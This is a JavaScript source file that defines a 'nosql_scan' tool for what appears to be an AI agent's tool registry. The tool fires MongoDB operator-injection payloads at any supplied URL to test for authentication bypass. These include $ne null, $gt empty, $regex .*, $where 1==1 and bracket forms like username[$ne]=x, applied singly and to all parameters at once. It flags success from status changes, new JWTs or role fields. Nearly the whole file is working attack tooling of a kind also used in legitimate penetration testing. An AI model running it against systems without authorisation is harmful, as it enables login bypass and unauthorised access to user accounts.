import { defineTool } from "../registry.js";
import { DEFAULT_UA, headerValue, httpRequest } from "../lib/http.js";
import { buildCtx, ctxBaseline, ctxRequest, previewBody, responseDiff, similarity } from "../lib/web.js";
import { errMessage, toInt, truncate } from "../lib/util.js";

function mergedCtxRequest(ctx, overrides, opts) {
  // overrides: { param: value } applied on top of the existing context
  const entries = Object.entries(overrides);
  if (!entries.length) return ctxBaseline(ctx, opts);
  const first = entries[0];
  return ctxRequest(ctx, first[0], first[1], opts);
}

function buildInjectedRequest(ctx, allValues, opts) {
  // allValues: { param: value } for JSON body replacements or appended form/query keys
  if (ctx.kind === "json" && ctx.jsonBody && typeof ctx.jsonBody === "object" && !Array.isArray(ctx.jsonBody)) {
    const obj = { ...ctx.jsonBody };
    for (const [k, v] of Object.entries(allValues)) obj[k] = v;
    return httpRequest(ctx.url.toString(), {
      method: ctx.method,
      headers: { ...ctx.headers },
      body: JSON.stringify(obj),
      followRedirects: false,
      timeoutMs: opts.timeoutMs,
      maxBytes: 300000,
    });
  }
  const url = new URL(ctx.url.toString());
  const add = (k, v) => url.searchParams.append(k, String(v));
  let body = null;
  const headers = { ...ctx.headers };
  if (ctx.method === "GET" || ctx.method === "HEAD") {
    for (const [k, v] of Object.entries(allValues)) add(k, v);
  } else if (ctx.kind === "form") {
    const f = new URLSearchParams(ctx.form || undefined);
    for (const [k, v] of Object.entries(allValues)) f.append(k, String(v));
    body = f.toString();
    if (!headerValue(headers, "content-type")) headers["Content-Type"] = "application/x-www-form-urlencoded";
  } else if (ctx.kind === "raw" && ctx.data) {
    const extra = new URLSearchParams(Object.entries(allValues).map(([k, v]) => [k, String(v)])).toString();
    body = ctx.data.includes("{{param}}") ? ctx.data.split("{{param}}").join(extra) : `${ctx.data}&${extra}`;
  } else {
    for (const [k, v] of Object.entries(allValues)) add(k, v);
  }
  return httpRequest(url.toString(), { method: ctx.method, headers, body, followRedirects: false, timeoutMs: opts.timeoutMs, maxBytes: 300000 });
}

function looksLikeAuthBypass(baseline, res, diff) {
  const strong = [];
  const baseStatus = baseline.status;
  const resStatus = res.status;
  if (baseStatus >= 400 && resStatus >= 200 && resStatus < 400 && resStatus !== baseStatus) strong.push(`status changed ${baseStatus} -> ${resStatus}`);
  if (!diff.same_status && resStatus >= 200 && resStatus < 300) strong.push(`HTTP ${baseStatus} -> ${resStatus}`);
  const locBase = headerValue(baseline.headers, "location") || "";
  const locRes = headerValue(res.headers, "location") || "";
  if (locRes && locBase !== locRes) strong.push(`redirect Location changed: ${truncate(locRes, 120)}`);
  if (/\beyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\b/.test(res.body) && !/\beyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\b/.test(baseline.body)) strong.push("response now contains a JWT token");
  if (/"?(access_token|refresh_token|id_token|isAdmin|is_admin|role)"?\s*:\s*"?/i.test(res.body) && !/"?(access_token|refresh_token|id_token|isAdmin|is_admin)"?\s*:/i.test(baseline.body)) strong.push("response now contains token/role fields");
  if (diff.body_changed && diff.similarity < 0.82) strong.push(`response body changed substantially (similarity ${diff.similarity}, ${res.bytes} vs ${baseline.bytes} bytes)`);
  return strong;
}

defineTool({
  id: "nosql_scan",
  label: "NoSQL injection scanner",
  group: "web",
  brief: "Test JSON, form and query parameters for MongoDB operator injection ($ne, $gt, $regex, $exists) and auth bypass.",
  description:
    "Test request parameters for NoSQL injection (primarily MongoDB/Express). For JSON bodies it replaces parameter values with operator objects ($ne, $gt, $gte, $regex, $exists, $where, $in) and also tries an all-parameters $ne:null auth-bypass body. For form/query bodies it appends bracket-notation operators like username[$ne]=x, username[$gt]=, username[$regex]=.*, username[$exists]=true individually and combined across all parameters. Compares every probe against the baseline and reports strong signals (status change, redirect change, new JWT/role fields, big body divergence) as likely bypasses.",
  parameters: {
    type: "object",
    properties: {
      url: { type: "string", description: "Target URL (with query params for GET, or auth endpoint)" },
      params: { type: "string", description: "Comma-separated parameter names (defaults to query/body keys)" },
      method: { type: "string", enum: ["GET", "POST", "PUT", "PATCH"], description: "HTTP method" },
      data: { type: "string", description: "Request body (JSON or form-urlencoded)" },
      headers: { type: "object", description: "Optional request headers" },
      timeout_ms: { type: "integer", description: "Per-request timeout ms (default 10000, max 25000)" },
    },
    required: ["url"],
  },
  timeoutMs: 150000,
  async execute(args) {
    const ctx = buildCtx(args);
    if (!ctx.params.length) throw new Error("no parameters found — pass params=[name] (and data for POST/PUT)");
    const params = ctx.params.slice(0, 10);
    const timeoutMs = toInt(args.timeout_ms, 10000, 2000, 25000);
    const opts = { timeoutMs, followRedirects: false };
    const baseline = await ctxBaseline(ctx, opts);
    const findings = [];
    const checks = [];
    const record = (param, payload, res, label) => {
      const diff = responseDiff(baseline, res);
      const signals = looksLikeAuthBypass(baseline, res, diff);
      const entry = {
        param,
        payload: label,
        status: res.status,
        bytes: res.bytes,
        similarity: diff.similarity,
        status_changed: !diff.same_status,
        body_changed: diff.body_changed,
        signals,
      };
      checks.push(entry);
      if (signals.length) {
        const confidence = !diff.same_status || signals.some((s) => /JWT|token|Location|similarity/.test(s)) ? "high" : "medium";
        findings.push({
          type: "nosql_injection",
          confidence,
          param,
          payload,
          status: res.status,
          baseline_status: baseline.status,
          similarity: diff.similarity,
          signals,
          evidence: truncate(previewBody(res, 260), 260),
        });
      }
      return entry;
    };
    if (ctx.kind === "json") {
      const operatorPayloads = [
        { label: "$ne null", value: { $ne: null } },
        { label: "$ne empty", value: { $ne: "" } },
        { label: "$gt empty", value: { $gt: "" } },
        { label: "$regex all", value: { $regex: ".*" } },
        { label: "$exists true", value: { $exists: true } },
        { label: "$in array", value: { $in: ["admin", "administrator", "root", "user"] } },
      ];
      for (const param of params) {
        for (const p of operatorPayloads) {
          try {
            const res = await ctxRequest(ctx, param, p.value, opts);
            record(param, p.value, res, p.label);
          } catch (e) {
            checks.push({ param, payload: p.label, error: errMessage(e) });
          }
        }
      }
      // Combined auth-bypass bodies
      const combos = [
        { label: "all params $ne null", map: Object.fromEntries(params.map((p) => [p, { $ne: null }])) },
        { label: "all params $gt empty", map: Object.fromEntries(params.map((p) => [p, { $gt: "" }])) },
        { label: "all params $regex .*", map: Object.fromEntries(params.map((p) => [p, { $regex: ".*" }])) },
      ];
      for (const combo of combos) {
        try {
          const res = await buildInjectedRequest(ctx, combo.map, { timeoutMs });
          record("(all)", combo.map, res, combo.label);
        } catch (e) {
          checks.push({ param: "(all)", payload: combo.label, error: errMessage(e) });
        }
      }
      if (typeof args.data === "string" && args.data.trim().startsWith("{") && ctx.jsonBody && typeof ctx.jsonBody === "object") {
        // $where variant and nested query object (for JSON APIs that wrap filters)
        try {
          const body = JSON.stringify({ ...ctx.jsonBody, $where: "1==1" });
          const res = await httpRequest(ctx.url.toString(), { method: ctx.method, headers: { ...ctx.headers }, body, followRedirects: false, timeoutMs, maxBytes: 300000 });
          record("$where", "$where: 1==1", res, "$where true");
        } catch { /* noop */ }
      }
    } else {
      const suffixes = [
        { suffix: "[$ne]", value: "x", label: "[$ne]=x" },
        { suffix: "[$gt]", value: "", label: "[$gt]=" },
        { suffix: "[$regex]", value: ".*", label: "[$regex]=.*" },
        { suffix: "[$exists]", value: "true", label: "[$exists]=true" },
      ];
      for (const param of params) {
        for (const s of suffixes) {
          try {
            const res = await ctxRequest(ctx, `${param}${s.suffix}`, s.value, opts);
            record(`${param}${s.suffix}`, s.value, res, s.label);
          } catch (e) {
            checks.push({ param: `${param}${s.suffix}`, payload: s.label, error: errMessage(e) });
          }
        }
      }
      for (const s of [
        { suffix: "[$ne]", value: "x", label: "all params [$ne]=x" },
        { suffix: "[$gt]", value: "", label: "all params [$gt]=" },
      ]) {
        try {
          const map = Object.fromEntries(params.map((p) => [`${p}${s.suffix}`, s.value]));
          const res = await buildInjectedRequest(ctx, map, { timeoutMs });
          record("(all)", map, res, s.label);
        } catch (e) {
          checks.push({ param: "(all)", payload: s.label, error: errMessage(e) });
        }
      }
      // JSON-in-form trick: send JSON operators inside form fields
      try {
        const map = Object.fromEntries(params.map((p) => [p, JSON.stringify({ $ne: null })]));
        const res = await buildInjectedRequest(ctx, map, { timeoutMs });
        record("(all)", map, res, "form fields as JSON $ne:null");
      } catch { /* noop */ }
    }
    return {
      url: ctx.url.toString(),
      method: ctx.method,
      body_kind: ctx.kind,
      tested_params: params,
      baseline: { status: baseline.status, bytes: baseline.bytes, location: headerValue(baseline.headers, "location") || undefined },
      probe_count: checks.length,
      vulnerable: findings.some((f) => f.confidence === "high"),
      candidate: findings.length > 0,
      findings: findings.slice(0, 30),
      checks,
    };
  },
});
